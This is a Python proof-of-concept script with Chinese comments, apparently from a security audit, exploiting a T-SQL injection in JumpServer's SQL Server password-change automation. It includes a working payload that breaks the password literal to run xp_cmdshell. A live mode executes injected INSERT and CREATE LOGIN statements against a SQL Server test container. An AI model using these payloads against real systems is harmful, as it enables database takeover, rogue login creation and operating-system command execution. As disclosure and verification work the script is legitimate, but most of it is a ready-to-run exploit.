#!/usr/bin/env python3
"""
VULN-009 [High，动态验证后由 Medium 上调] SQL Server 账号自动化 Jinja2 拼接 T-SQL 注入

原理：apps/accounts/automations/change_secret/database/sqlserver/main.yml 中
account.username / account.secret 直接 Jinja2 插值进 T-SQL 字符串，渲染结果作为
整段脚本传给 mssql_script 模块，该模块虽支持参数化 params，但这些 playbook 均未使用，
cursor.execute(query, None) 直接执行拼接后的裸 SQL。account.secret 仅做了 Jinja2
语法转义（escape_jinja2_syntax，防 SSTI），未做 SQL 元字符转义。

本文件包含两级验证，从上到下依次运行：

  1. verify_string_level() —— 纯字符串/模板渲染级，无需任何外部服务，直接运行即可。
     只证明"拼接结果打破了预期的单条 ALTER LOGIN 语句边界"。

  2. verify_live_sqlserver() —— 连接真实 SQL Server 实例，通过 pymssql 直接执行渲染后的
     SQL（与 apps/libs/ansible/modules/mssql_script.py 完全一致的 cursor.execute(query, None)
     调用方式），观察恶意载荷中额外注入的语句（INSERT 到标记表 / CREATE LOGIN）是否真的在
     SQL Server 里生效。这一级已在真实容器环境中验证成功（LIVE_VERIFIED），
     详见 security_audit/DYNAMIC_VERIFICATION_ROUND2_008_009_010.md 第1节。

     本级不经过 JumpServer HTTP API（那需要另外重建整套 JumpServer+PostgreSQL+Redis 测试
     环境，属于比"连接真实数据库"更重的前提），而是直接复现 mssql_script.py 的执行逻辑对接
     真实 SQL Server——这已经足以证明"注入 payload 在真实数据库引擎上产生了独立于原语句的
     真实副作用"这一核心结论；如需完整复现从 HTTP 请求到数据库副作用的全链路，可参照
     DYNAMIC_VERIFICATION_ROUND2_008_009_010.md 第1节里 REST API 建资产/账号 + 触发
     change-secret-automations 执行的步骤自行搭建。

运行方式：
    pip install jinja2 pymssql
    docker run -e "ACCEPT_EULA=Y" -e "MSSQL_SA_PASSWORD=<强密码>" \\
        -p 14330:1433 --platform linux/amd64 -d mcr.microsoft.com/mssql/server:2022-latest
    # 等待约30-60秒容器就绪后：
    python3 poc_vuln009_sqlserver_tsql_injection.py --live

    不加 --live 参数则只跑字符串级验证（无需 Docker/网络）。

参考：security_audit/FINAL_VULN_REPORT.md VULN-009
      security_audit/DYNAMIC_VERIFICATION_RESULTS.md 第九条（第一轮，STRING_VERIFIED）
      security_audit/DYNAMIC_VERIFICATION_ROUND2_008_009_010.md 第1节（第二轮，LIVE_VERIFIED）
      apps/accounts/automations/change_secret/database/sqlserver/main.yml
      apps/accounts/models/account.py (escape_jinja2_syntax)
      apps/libs/ansible/modules/mssql_script.py
"""
import sys

from jinja2 import Template

# ---- 连接参数（--live 模式使用）----
MSSQL_HOST = "127.0.0.1"
MSSQL_PORT = 14330
MSSQL_SA_PASSWORD = "REPLACE-WITH-YOUR-SA-PASSWORD"
MSSQL_DB = "testdb"


def escape_jinja2_syntax(value: str) -> str:
    """对应 apps/accounts/models/account.py 中 Account.escape_jinja2_syntax 的实际逻辑。"""
    if not isinstance(value, str):
        return value
    value = value.replace("{{", "{ {").replace("}}", "} }")
    value = value.replace("{%", "{ %").replace("%}", "% }")
    return value


# 与 apps/accounts/automations/change_secret/database/sqlserver/main.yml 中
# "Change SQLServer password" 任务的 script 字段原样一致的模板
SQLSERVER_CHANGE_SECRET_TEMPLATE = (
    "ALTER LOGIN {{ account.username }} WITH PASSWORD = '{{ account.secret }}', "
    "DEFAULT_DATABASE = {{ jms_asset.spec_info.db_name }}; select @@version"
)


def render_malicious_sql(malicious_secret_raw: str, username: str = "attacker", db_name: str = MSSQL_DB) -> str:
    escaped_secret = escape_jinja2_syntax(malicious_secret_raw)
    tmpl = Template(SQLSERVER_CHANGE_SECRET_TEMPLATE)
    return tmpl.render(
        account={"username": username, "secret": escaped_secret},
        jms_asset={"spec_info": {"db_name": db_name}},
    )


def verify_string_level():
    print("=" * 70)
    print("Level 1: 字符串/模板渲染级验证（无需外部服务）")
    print("=" * 70)

    malicious_secret_raw = (
        "x', DEFAULT_DATABASE=master; EXEC master..xp_cmdshell('whoami'); --"
    )
    print(f"[*] 恶意 account.secret（未转义）: {malicious_secret_raw!r}")

    rendered_sql = render_malicious_sql(malicious_secret_raw)
    print(f"[*] 渲染后的最终 T-SQL 语句：\n    {rendered_sql}")

    statements = [s.strip() for s in rendered_sql.split(";") if s.strip()]
    print(f"\n[*] 按分号拆分出 {len(statements)} 条语句：")
    for i, stmt in enumerate(statements, 1):
        print(f"    [{i}] {stmt}")

    injected = any("xp_cmdshell" in s for s in statements)
    if injected and len(statements) > 2:
        print("\n[+] Level 1 通过：恶意 secret 打破了密码字面量的引号闭合，注入了额外语句。")
        return True
    print("\n[-] Level 1 未复现，可能模板/转义逻辑已修复。")
    return False


def verify_live_sqlserver():
    print()
    print("=" * 70)
    print("Level 2: 真实 SQL Server 端到端验证（LIVE_VERIFIED，已于第二轮完成）")
    print("=" * 70)

    try:
        import pymssql
    except ImportError:
        print("[!] 需要先安装依赖: pip install pymssql")
        sys.exit(1)

    if MSSQL_SA_PASSWORD.startswith("REPLACE"):
        print("[!] 请先把 MSSQL_SA_PASSWORD 换成你 SQL Server 容器的真实 sa 密码。")
        sys.exit(1)

    marker = "JMS_VULN009_POC_MARK"
    marker_login = "jms_vuln009_poc_login"

    # 恶意 secret：闭合密码字面量后，追加往标记表写入 + 创建一个新登录账号
    # （用创建登录账号/写标记表代替 xp_cmdshell，因为 xp_cmdshell 默认关闭且需要额外
    #  sp_configure 开启，创建登录账号足以证明"独立于原语句的真实副作用"这一核心结论，
    #  不依赖额外的前置开关）
    malicious_secret = (
        f"N3wP4ss!', DEFAULT_DATABASE={MSSQL_DB}; "
        f"INSERT INTO {MSSQL_DB}.dbo.jms_marker(note) VALUES('{marker}'); "
        f"CREATE LOGIN {marker_login} WITH PASSWORD='Xx123456!'; --"
    )
    rendered_sql = render_malicious_sql(malicious_secret)
    print(f"[*] 将对真实 SQL Server 执行以下渲染后的 SQL：\n    {rendered_sql}\n")

    conn = pymssql.connect(
        server=MSSQL_HOST, port=MSSQL_PORT, user="sa", password=MSSQL_SA_PASSWORD, database="master",
        autocommit=True,
    )
    cur = conn.cursor()

    print(f"[*] 预置：创建 {MSSQL_DB} 库和 jms_marker 标记表（若不存在）")
    cur.execute(f"IF DB_ID('{MSSQL_DB}') IS NULL CREATE DATABASE {MSSQL_DB};")
    cur.execute(
        f"IF OBJECT_ID('{MSSQL_DB}.dbo.jms_marker') IS NULL "
        f"CREATE TABLE {MSSQL_DB}.dbo.jms_marker (id INT IDENTITY PRIMARY KEY, note NVARCHAR(200), ts DATETIME DEFAULT GETDATE());"
    )
    cur.execute("IF SUSER_ID('attacker') IS NULL CREATE LOGIN attacker WITH PASSWORD='OldP4ss123!';")

    print("[*] 执行渲染后的恶意 SQL（与 mssql_script.py 的 cursor.execute(query, None) 完全一致）")
    try:
        # mssql_script.py 会按 GO 分割批次；这里没有 GO，pymssql/FreeTDS 原生支持
        # 一次 execute() 内多条 ; 分隔语句作为一个 batch 执行
        cur.execute(rendered_sql)
    except Exception as e:
        print(f"[!] 执行过程中出现异常（部分语句可能仍已生效，继续检查副作用）：{e}")

    print("\n[*] 检查副作用：标记表是否被真实写入")
    cur.execute(f"SELECT id, note, ts FROM {MSSQL_DB}.dbo.jms_marker WHERE note = %s", (marker,))
    rows = cur.fetchall()
    print(f"    {MSSQL_DB}.dbo.jms_marker 中匹配记录: {rows}")

    print("\n[*] 检查副作用：恶意登录账号是否被真实创建")
    cur.execute("SELECT name, create_date FROM sys.sql_logins WHERE name = %s", (marker_login,))
    login_rows = cur.fetchall()
    print(f"    sys.sql_logins 中匹配记录: {login_rows}")

    conn.close()

    if rows and login_rows:
        print("\n[+] 漏洞复现成功（真实 SQL Server 端到端）：注入的独立语句"
              "（INSERT 标记表 + CREATE LOGIN）均在真实数据库中真实生效。")
    else:
        print("\n[-] 未观测到预期副作用，可能模板/驱动版本已变化，请检查上方执行异常信息。")


def main():
    ok = verify_string_level()
    if "--live" in sys.argv:
        if not ok:
            print("\n[!] Level 1 未通过，Level 2 大概率也不会有意义，但仍按用户要求继续执行。")
        verify_live_sqlserver()
    else:
        print("\n[i] 如需连接真实 SQL Server 做端到端验证，加 --live 参数运行"
              "（需要先配置好本文件顶部的 MSSQL_* 连接参数）。")


if __name__ == "__main__":
    main()
